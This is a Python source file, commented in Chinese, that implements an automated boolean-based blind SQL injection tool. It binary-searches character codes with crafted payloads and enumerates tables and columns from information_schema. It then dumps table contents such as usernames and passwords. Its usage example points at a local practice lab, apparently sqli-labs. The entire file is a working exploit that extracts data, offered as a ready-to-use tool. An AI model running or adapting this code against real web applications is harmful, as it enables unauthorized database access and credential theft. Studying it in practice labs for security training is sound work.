"""
布尔盲注流程（从 sqli_blind.py 抽出）。

职责：
    只负责"怎么猜数据"：
      1. 逐位二分查找字符的 ASCII 码；
      2. 把猜出的长字符串还原成 {列1: 列2}。

依赖：
    sqli_blind.SQLInjection 提供 HTTP 请求、参数解析、判断标志探测等基础能力，
    本类只继承并补充盲注流程，不重复实现这些逻辑。

用法：
    from Bool_sqli import BoolSQLi

    with BoolSQLi(
        url="http://127.0.0.1:8082/Less-8/?id=1",
        table_name="users",
        columns=["username", "password"],
        prefix="-1'",
        suffix=" -- ",
        op="OR",
    ) as tool:
        data = tool.run()      # 自动探测标志 + 二分猜解
        print(data)
"""

import requests


from sqli_blind import SQLInjection


class BoolSQLi(SQLInjection):
    """布尔盲注：逐位二分猜解，并把结果还原为字典。

    构造函数直接继承 SQLInjection，不重写：
    调用方仍然可以传 url / table_name / columns / prefix / op 等参数。
    """

    # 二分查找的范围：可见 ASCII
    ascii_lower_bound = 0
    ascii_upper_bound = 127

    # group_concat 用逗号分隔记录，concat_ws 用冒号分隔同一条记录的多列
    record_separate = ","
    field_separate = ":"

    # 注入类型：这个类做的是布尔盲注
    injection_type = "布尔盲注"

    def run(self):
        """一步完成：没有判断标志就先自动探测，然后逐字符猜解。"""
        if not self.keyword and not self.detect_keyword():
            return None
        return self.blind_sql()

    def get_sql_database(self, sql):
        if not self.keyword:
            return None
        result = ""
        param = self._resolve_param()
        for pos in range(1, self.max_length + 1):
            lower = self.ascii_lower_bound
            upper = self.ascii_upper_bound
            found_ascii = -1
            while upper >= lower:
                mid = (lower + upper) // 2
                payload = (
                    f"{self.prefix} {self.op} "
                    f"ascii(substr(({sql}),{pos},1))>{mid} "
                    f"{self.suffix}"
                )
                try:
                    response = self._get(param, payload)
                except requests.RequestException as ex:
                    self.log_error(f"第{pos}位 {mid} 时请求异常：{ex}")
                    return None
                if self.keyword in response.text:
                    lower = mid + 1
                else:
                    upper = mid - 1
                    found_ascii = mid
            if found_ascii <= 0:
                break
            result += chr(found_ascii)
            self.log_info(f"第{pos}位,当前字符为{result}")
        return result

    def _choose_target(self, structure):
        table = next(iter(structure))
        columns = structure[table]
        if not columns:
            return None, []
        return table, columns

    def blind_sql(self):
        """逐位二分猜解，返回 {列1: 列2} 形式的字典。"""
        # 逐位二分：ascii(substr(...)) > mid，真则往大找，假则记下 mid 往小找
        if not self.keyword:
            self.log_error(
                "还没有判断标志（keyword），请先调用 detect_keyword()，或构造时手动传 keyword"
            )
            return None

        self.log_info(f"[+] 注入类型：{self.injection_type}")

        self.log_info("开始逐位二分猜解表名: --->")
        i = 0
        tables = []
        while True:
            sql = f"select table_name from information_schema.tables where table_schema=database() limit {i},1"
            table_name = self.get_sql_database(sql)
            if not table_name or table_name == "":
                self.log_error("获取表名完毕或为空")
                break
            self.log_info(f"{table_name} 添加到结果集")
            tables.append(table_name)
            i += 1
        if not tables:
            self.log_info("获取表名失败，可能不是盲注或数据库中没有表")
            return None
        self.log_info("开始逐位二分猜解列名: --->")
        structure = {}
        for target_columns in tables:
            j = 0
            columns = []

            while True:
                sql = f"select column_name from information_schema.columns where table_name=0x{target_columns.encode().hex()} limit {j},1"
                column_name = self.get_sql_database(sql)
                if not column_name or column_name == "":
                    self.log_error(f"获取列名完毕或为空")
                    break
                self.log_info(f"{column_name} 添加到结果集")
                columns.append(column_name)
                j += 1
            structure[target_columns] = columns
        if not columns:
            self.log_error("获取列名失败，可能不是盲注或数据库中没有列")
            return None
        if not structure:
            return None
        if not self.table_name or not self.columns:
            table, columns = self._choose_target(structure)
            if not table:
                return structure
            self.table_name = table
            self.columns = columns
            self.concat_target = self._build_concat_target()
            self.log_info(f"选择目标表: {self.table_name}，目标列: {self.columns}")

        param = self._resolve_param()

        inner_query = (
            f"select group_concat({self.concat_target}) from {self.table_name}"
        )

        result = ""
        for position in range(
            1, self.max_length + 1
        ):  # 内置函数 range()：生成 1 ~ max_length 的字符位置序号
            lower_bound = self.ascii_lower_bound
            upper_bound = self.ascii_upper_bound
            found_ascii = -1
            while lower_bound <= upper_bound:
                middle = (lower_bound + upper_bound) // 2
                payload = (
                    f"{self.prefix} {self.op} "
                    f"ascii(substr(({inner_query}),{position},1))> {middle}"
                    f"{self.suffix}"
                )
                try:
                    response = self._get(param, payload)
                except requests.RequestException as exception:
                    self.log_error(
                        f"第 {position} 位试字符, 二分 mid:{middle} 请求异常，跳过：{exception}"
                    )
                    found_ascii = 0
                    break

                if self.keyword in response.text:
                    lower_bound = middle + 1
                else:
                    found_ascii = middle
                    upper_bound = middle - 1

            if found_ascii <= 0:
                self.log_info(f"第 {position} 位无效字符")
                break

            character = chr(found_ascii)  # 内置函数 chr()：把 ASCII 码转回字符
            result += character
            self.log_info(f"第 {position} 位 = {found_ascii}:{character}")

        current_dict = {}
        records = result.split(self.record_separate)
        for record in records:
            if self.field_separate in record:
                # partition：只按第一个冒号拆，值里再有冒号也不会丢
                key, _, value = record.partition(self.field_separate)
                current_dict[key.strip()] = value.strip()
            else:
                current_dict[record.strip()] = ""

        return current_dict
